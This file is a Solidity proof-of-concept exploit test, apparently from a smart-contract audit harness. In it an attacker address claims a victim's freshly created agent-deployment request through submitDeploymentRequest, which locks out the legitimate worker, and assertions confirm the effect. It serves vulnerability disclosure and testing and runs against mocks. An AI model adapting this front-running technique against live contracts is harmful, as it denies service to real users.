// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xBEEF);
    address internal worker = address(0xCAFE);
    address internal attacker = address(0xA77AC);

    function _createRequest(address user, uint256 tokenId, bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        // Before: legitimate worker claims a fresh request successfully.
        bytes32 pidA = keccak256("pidA");
        bytes32 reqA = _createRequest(victim, 1, pidA);
        vm.prank(worker);
        bool okBefore = _probe(
            "workerClaimsRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legitimate worker could not claim fresh request");

        // Attack: victim creates a fresh request, attacker claims it.
        bytes32 pidB = keccak256("pidB");
        bytes32 reqB = _createRequest(victim, 2, pidB);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After: legitimate worker can no longer claim the attacked request.
        vm.prank(worker);
        bool okAfter = _probe(
            "workerClaimsRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legitimate worker still able to claim attacked request");
    }
}
